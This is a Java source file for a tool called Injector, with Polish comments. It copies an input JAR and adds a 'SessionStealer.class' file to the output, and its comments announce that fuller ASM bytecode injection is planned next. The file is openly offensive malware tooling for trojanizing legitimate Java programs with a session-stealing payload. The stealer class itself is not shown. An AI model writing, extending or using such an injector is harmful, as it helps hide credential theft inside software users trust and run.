import org.objectweb.asm.*;
import java.io.*;
import java.nio.file.*;
import java.util.zip.*;
import java.util.*;
import org.json.simple.*;
import org.json.simple.parser.*;

public class Injector {
    public static void main(String[] args) throws Exception {
        if (args.length != 3) {
            System.err.println("Usage: Injector <input.jar> <SessionStealer.class> <output.jar>");
            System.exit(1);
        }

        Path inputJar = Paths.get(args[0]);
        Path stealerClass = Paths.get(args[1]);
        Path outputJar = Paths.get(args[2]);

        // Na razie prosta wersja - tylko dodajemy klasę
        // Pełne ASM wstrzyknięcie dodamy w następnym kroku
        try (ZipFile zin = new ZipFile(inputJar.toFile());
             ZipOutputStream zout = new ZipOutputStream(new FileOutputStream(outputJar.toFile()))) {

            Enumeration<? extends ZipEntry> entries = zin.entries();
            while (entries.hasMoreElements()) {
                ZipEntry entry = entries.nextElement();
                zout.putNextEntry(new ZipEntry(entry.getName()));
                try (InputStream is = zin.getInputStream(entry)) {
                    is.transferTo(zout);
                }
                zout.closeEntry();
            }

            // Dodajemy SessionStealer.class
            zout.putNextEntry(new ZipEntry("SessionStealer.class"));
            Files.copy(stealerClass, zout);
            zout.closeEntry();
        }

        System.out.println("OK");
    }
}